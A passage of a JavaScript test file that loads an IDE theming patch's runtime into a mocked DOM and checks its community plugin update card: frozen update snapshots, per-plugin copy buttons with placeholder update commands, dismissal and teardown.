  bodyEl.appendChild(modal);

  const doc = {
    readyState: 'complete',
    hidden: false,
    documentElement: docEl,
    head: headEl,
    body: bodyEl,
    activeElement: null,
    createElement: (t) => new MiniElement(t),
    createElementNS: (_ns, t) => new MiniElement(t),
    getElementById: (id) => docEl.querySelector(`#${id}`),
    getElementsByTagName: (t) => (t === 'head' ? [headEl] : []),
    querySelector: (s) => docEl.querySelector(s),
    querySelectorAll: (s) => docEl.querySelectorAll(s),
    createTreeWalker: () => ({ nextNode: () => null }),
    addEventListener() {},
    removeEventListener() {},
    execCommand: () => true
  };

  const sentActions = [];
  const copiedTexts = [];
  const storageMap = new Map();
  class StorageMock {
    getItem(k) {
      return storageMap.has(k) ? storageMap.get(k) : null;
    }
    setItem(k, v) {
      storageMap.set(String(k), String(v));
    }
    removeItem(k) {
      storageMap.delete(k);
    }
  }
  const localStorageMock = new StorageMock();

  const win = {
    location: { protocol: 'vscode-file:', hostname: '', pathname: '/', search: '', hash: '', href: 'vscode-file://vscode-app/index.html' },
    history: { pushState() {}, replaceState() {} },
    Event: class Event {
      constructor(t) {
        this.type = t;
      }
    },
    CustomEvent: class CustomEvent {
      constructor(t, o) {
        this.type = t;
        this.detail = o?.detail;
      }
    },
    NodeFilter: { SHOW_TEXT: 4, FILTER_ACCEPT: 1, FILTER_REJECT: 2, FILTER_SKIP: 3 },
    performance: { now: () => Date.now() },
    CSS: { escape: (s) => String(s) },
    __APP_CONFIG__: { productName: 'antigravity' },
    navigator: {
      platform: 'MacIntel',
      clipboard: {
        writeText: (txt) => {
          copiedTexts.push(txt);
          return Promise.resolve();
        }
      }
    },
    document: doc,
    Storage: StorageMock,
    localStorage: localStorageMock,
    MutationObserver: class {
      observe() {}
      disconnect() {}
    },
    ResizeObserver: class {
      observe() {}
      disconnect() {}
    },
    WeakMap,
    WeakSet,
    Set,
    Map,
    Object,
    Array,
    JSON,
    Promise,
    Number,
    String,
    Boolean,
    RegExp,
    Date,
    Math,
    URL,
    console,
    queueMicrotask,
    setTimeout,
    clearTimeout,
    setInterval: () => 1,
    clearInterval() {},
    requestAnimationFrame: (cb) => setTimeout(cb, 0),
    cancelAnimationFrame: (id) => clearTimeout(id),
    getComputedStyle: () => ({ getPropertyValue: () => '' }),
    matchMedia: () => ({ matches: false, addEventListener() {}, removeEventListener() {} }),
    addEventListener() {},
    removeEventListener() {},
    __agUpdateAction: (payloadStr) => {
      sentActions.push(JSON.parse(payloadStr));
    }
  };
  win.window = win;
  win.top = win;
  win.globalThis = win;

  const runtimeCode = fs.readFileSync(path.join(CN_ROOT, 'core', 'runtime.js'), 'utf8');
  const makeBootPayload = (enabled, pluginUpdates) => ({
    version: '20261224-v6.4.0',
    platform: 'darwin',
    hostThemeMode: 'light',
    enabled,
    preset: 'morandi',
    darkPreset: 'onyx',
    installedLocale: 'zh-CN',
    cssText: '/* stub */',
    customCss: '',
    themeVars: {},
    darkThemeVars: {},
    i18nDict: { Settings: '设置' },
    i18nOverrideKeys: [],
    modules: {
      i18n: true,
      updateCheck: true,
      pluginUpdateCheck: true,
      customJs: true
    },
    updateStatus: {
      enabled: true,
      currentVersion: '6.4.0',
      latestVersion: '6.4.0',
      updateAvailable: false,
      dismissed: false,
      checkedAt: '2026-12-24T01:00:00Z',
      checking: false,
      upgrading: false,
      pluginUpdates
    },
    customJs: `
      window.__test_observed_snapshots = [];
      ctx.onPluginUpdatesChange((snap) => {
        window.__test_observed_snapshots.push(snap);
      });
    `
  });

  const initialPluginUpdates = {
    enabled: true,
    checking: false,
    checkedAt: '2026-12-24T01:00:00Z',
    count: 2,
    availableCount: 2,
    dismissedCount: 0,
    items: {
      'quiet-light': {
        id: 'quiet-light',
        name: 'Quiet Light 配色',
        repo: 'GuyunLuke/antigravity-quiet-light-theme',
        currentVersion: '1.0.0',
        latestVersion: '1.0.2',
        updateAvailable: true,
        dismissed: false,
        checkedAt: '2026-12-24T01:00:00Z',
        releaseUrl: 'https://github.com/GuyunLuke/antigravity-quiet-light-theme/releases/tag/v1.0.2',
        updateHint: 'cmd-quiet-light'
      },
      'agy-orch': {
        id: 'agy-orch',
        name: 'AGY Orch',
        repo: 'linziyanleo/agy-orch',
        currentVersion: '2.0.0',
        latestVersion: '2.1.0',
        updateAvailable: true,
        dismissed: false,
        checkedAt: '2026-12-24T01:00:00Z',
        releaseUrl: 'https://github.com/linziyanleo/agy-orch/releases/tag/2.1.0',
        updateHint: 'cmd-agy-orch'
      }
    }
  };

  const execBoot = (payload) => {
    const scriptSrc = runtimeCode.replace('})(__AG_BOOT_PAYLOAD__);', () => `})(${JSON.stringify(payload)});`);
    vm.runInNewContext(scriptSrc, win, { filename: 'runtime-vm-issue101.js' });
  };

  execBoot(makeBootPayload(true, initialPluginUpdates));

  // Verify frozen ctx.pluginUpdates immunity
  const snap1 = win.__AG_PATCH_CTX__.pluginUpdates;
  assert.equal(snap1.count, 2);
  assert.equal(snap1.availableCount, 2);
  assert.equal(Object.isFrozen(snap1), true);
  assert.equal(Object.isFrozen(snap1.items), true);
  assert.equal(Object.isFrozen(snap1.items['quiet-light']), true);
  let threwOnMutate = false;
  try {
    'use strict';
    snap1.items['quiet-light'].latestVersion = '9.9.9';
  } catch {
    threwOnMutate = true;
  }
  assert.equal(threwOnMutate, true, 'ctx.pluginUpdates items must be deeply frozen');

  // Appearance nav dot must light up even when patch itself is up-to-date!
  assert.ok(navBtn.querySelector('[data-ag-update-nav-dot="1"]'), 'Appearance nav dot must light up on plugin update');

  // Plugin update card must render 2 items & isolate copy button state per plugin
  const pluginCard = card.querySelector('[data-ag-plugin-update-row="1"]');
  assert.ok(pluginCard, 'Plugin update row must mount when availableCount > 0');
  const itemRows = pluginCard.querySelectorAll('.ag-plugin-update-item');
  assert.equal(itemRows.length, 2);

  // D2: Visible command box must render exact updateHint text so user never copies blindly!
  const cmdBoxes = pluginCard.querySelectorAll('[data-ag-plugin-update-cmd="1"]');
  assert.equal(cmdBoxes.length, 2, 'Visible updateHint code box must render for each plugin with updateHint (D2)');
  assert.equal(cmdBoxes[0].textContent, 'cmd-quiet-light');
  assert.equal(cmdBoxes[1].textContent, 'cmd-agy-orch');

  const qlCopyBtn = itemRows[0].querySelectorAll('button')[0];
  const orchCopyBtn = itemRows[1].querySelectorAll('button')[0];
  assert.equal(qlCopyBtn.textContent, '复制更新指令');
  assert.equal(orchCopyBtn.textContent, '复制更新指令');

  qlCopyBtn.click();
  assert.equal(copiedTexts.at(-1), 'cmd-quiet-light');
  const refreshedItems = card.querySelector('[data-ag-plugin-update-row="1"]').querySelectorAll('.ag-plugin-update-item');
  assert.equal(refreshedItems[0].querySelectorAll('button')[0].textContent, '已复制 ✓');
  assert.equal(
    refreshedItems[1].querySelectorAll('button')[0].textContent,
    '复制更新指令',
    'Second plugin copy button must not falsely show Copied state'
  );

  // Simulate daemon pushing ignored state for both plugins
  win.__ag_on_update_status({
    enabled: true,
    currentVersion: '6.4.0',
    latestVersion: '6.4.0',
    updateAvailable: false,
    dismissed: false,
    checkedAt: '2026-12-24T01:00:00Z',
    checking: false,
    upgrading: false,
    pluginUpdates: {
      enabled: true,
      checking: false,
      checkedAt: '2026-12-24T01:00:00Z',
      count: 2,
      availableCount: 0,
      dismissedCount: 2,
      items: {
        'quiet-light': { ...initialPluginUpdates.items['quiet-light'], dismissed: true, dismissedVersion: '1.0.2' },
        'agy-orch': { ...initialPluginUpdates.items['agy-orch'], dismissed: true, dismissedVersion: '2.1.0' }
      }
    }
  });
  await new Promise((r) => setTimeout(r, 10));

  assert.equal(win.__test_observed_snapshots.length, 1, 'onPluginUpdatesChange must fire once on change');
  assert.equal(win.__test_observed_snapshots[0].dismissedCount, 2);
  assert.equal(card.querySelector('[data-ag-plugin-update-row="1"]'), null, 'Plugin card must collapse when 0 active');
  assert.equal(navBtn.querySelector('[data-ag-update-nav-dot="1"]'), null, 'Nav dot must clear when all ignored');
  const mainPatchRow = card.querySelector('[data-ag-patch-update-row="1"]');
  assert.ok(mainPatchRow.textContent.includes('2 个扩展更新已忽略'));
  const restoreBtn = mainPatchRow.querySelectorAll('button').find((b) => b.textContent === '恢复扩展提醒');
  assert.ok(restoreBtn, 'Restore ignored plugins button must render');
  restoreBtn.click();
  assert.equal(sentActions.at(-1).action, 'clearPluginDismiss');

  // Simulate teardown (`enabled: false`)
  execBoot(makeBootPayload(false, null));
  assert.equal(card.querySelector('[data-ag-plugin-update-row="1"]'), null);
  assert.equal(card.querySelector('[data-ag-patch-update-row="1"]'), null);
  assert.equal(win.__ag_clone_plugin_updates_snapshot, null);
  console.log('✓ 5. Runtime VM DOM UI card, per-plugin copy isolation, frozen ctx & clean teardown verified.');
}

console.log('=== ALL ISSUE #101 COMMUNITY PLUGIN UPDATE CHECKS PASSED (v6.4.0) ===');
